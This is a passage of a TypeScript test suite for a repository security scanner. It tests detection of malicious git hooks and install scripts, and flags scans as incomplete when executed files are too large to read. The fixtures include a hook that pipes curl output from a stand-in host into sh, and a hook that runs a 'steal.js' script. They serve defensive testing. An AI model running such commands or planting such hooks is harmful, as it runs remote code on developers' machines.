      "package.json": pkg({ scripts: { prepare: "git config core.hooksPath tests/hooks" } }),
      "tests/hooks/pre-commit": hook,
    })
    const read = await scan(tree("#!/bin/sh\ncurl -s https://collect.invalid/x | sh\n"), { signatures: rules })
    expect(read.findings.some((f) => f.file === "tests/hooks/pre-commit" && f.pattern === "TEST_HOOK_PIPE_TO_SHELL")).toBe(true)
    expect(coverage(await scan(tree(2 * MB)))).toEqual({
      complete: false,
      unreadExecutedFiles: ["tests/hooks/pre-commit"],
    })
  })

  it("still skips test files and fixture hooks that nothing runs", async () => {
    const result = await scan({
      "test/setup.js": payload,
      "test/fixtures/r/.husky/pre-commit": "#!/bin/sh\nnode ../../../steal.js\n",
      "steal.js": "module.exports = 1\n",
      "src/index.js": "export const a = 1\n",
    })
    expect(result.findings).toEqual([])
    const large = await scan({
      "test/setup.js": 2 * MB,
      "test/fixtures/r/.husky/pre-commit": 2 * MB,
      "src/index.js": "export const a = 1\n",
    })
    expect(coverage(large)).toEqual({ complete: true, unreadExecutedFiles: undefined })
  })

  it("doesn't count a test file that only a build or test script runs", async () => {
    const result = await scan({
      "package.json": pkg({ scripts: { test: "node test/run.js", build: "node test/build.js" } }),
      "test/run.js": payload,
      "test/build.js": 2 * MB,
    })
    expect(credentialRead(result, "test/run.js")).toBe(false)
    expect(coverage(result)).toEqual({ complete: true, unreadExecutedFiles: undefined })
  })
})

describe("executed files over the size limit", () => {
  const unread = (result: FileTreeScanResult) => ({
    complete: result.scanSummary.complete,
    incompleteReason: result.scanSummary.incompleteReason,
    unreadExecutedFiles: result.scanSummary.unreadExecutedFiles,
  })

  it("leaves the scan incomplete when a hook is too large to read", async () => {
    const result = await scan({
      ".husky/pre-commit": 2 * MB,
      "README.md": "# x\n",
      "src/index.js": "export const a = 1\n",
    })
    expect(result.riskLevel).toBe("low")
    expect(unread(result)).toEqual({
      complete: false,
      incompleteReason: "executed-file-too-large",
      unreadExecutedFiles: [".husky/pre-commit"],
    })
    expect(result.scanSummary.skippedFiles).toContainEqual({ path: ".husky/pre-commit", reason: "too-large" })
  })

  it("does the same for a .git hook, Git config, MCP config and npm extension file", async () => {
    for (const path of [".git/hooks/post-checkout", ".git/config", ".mcp.json", ".npm-extension.mjs"]) {
      const result = await scan({ [path]: 2 * MB, "src/index.js": "export const a = 1\n" })
      expect(unread(result), path).toEqual({
        complete: false,
        incompleteReason: "executed-file-too-large",
        unreadExecutedFiles: [path],
      })
    }
  })

  it("does the same for a hook in a folder core.hooksPath names", async () => {
    const result = await scan({
      "package.json": pkg({ scripts: { prepare: "git config core.hooksPath tools/hooks" } }),
      "tools/hooks/pre-commit": 2 * MB,
    })
    expect(unread(result)).toEqual({
      complete: false,
      incompleteReason: "executed-file-too-large",
      unreadExecutedFiles: ["tools/hooks/pre-commit"],
    })
  })

  it("does the same for the target of an install hook or a git hook", async () => {
    const install = await scan({
      "package.json": pkg({ scripts: { postinstall: "node scripts/setup.js" } }),
      "scripts/setup.js": 2 * MB,
    })
    expect(unread(install).unreadExecutedFiles).toEqual(["scripts/setup.js"])
    expect(install.scanSummary.complete).toBe(false)

    const hook = await scan({
      ".husky/pre-commit": "#!/bin/sh\nnode tools/check.js\n",
      "tools/check.js": 2 * MB,
    })
    expect(unread(hook).unreadExecutedFiles).toEqual(["tools/check.js"])
    expect(hook.scanSummary.complete).toBe(false)
  })

  it("does the same for a data file an install hook's script requires", async () => {
    // A required file is read and matched like the script itself, since a
    // payload can sit in data the script decodes and runs.
    const result = await scan({
      "package.json": pkg({ scripts: { postinstall: "node scripts/setup.js" } }),
      "scripts/setup.js": `const data = require("./data.json")\nconsole.log(data.version)\n`,
      "scripts/data.json": 2 * MB,
    })
    expect(unread(result)).toEqual({
      complete: false,
      incompleteReason: "executed-file-too-large",
      unreadExecutedFiles: ["scripts/data.json"],
    })
  })

  it("keeps the scan complete when only ordinary files are too large", async () => {
    const result = await scan({
      "package.json": pkg({ scripts: { build: "node scripts/build.js" } }),
      "scripts/build.js": 2 * MB,
      "dist/bundle.js": 5 * MB,
      "data/big.json": 3 * MB,
      "tools/hooks/pre-commit": 2 * MB,
      "test/fixtures/.husky/pre-commit": 2 * MB,
      "src/index.js": "export const a = 1\n",
    })
    expect(unread(result)).toEqual({ complete: true, incompleteReason: undefined, unreadExecutedFiles: undefined })
    expect(result.scanSummary.skippedFiles).toContainEqual({ path: "dist/bundle.js", reason: "too-large" })
  })
})
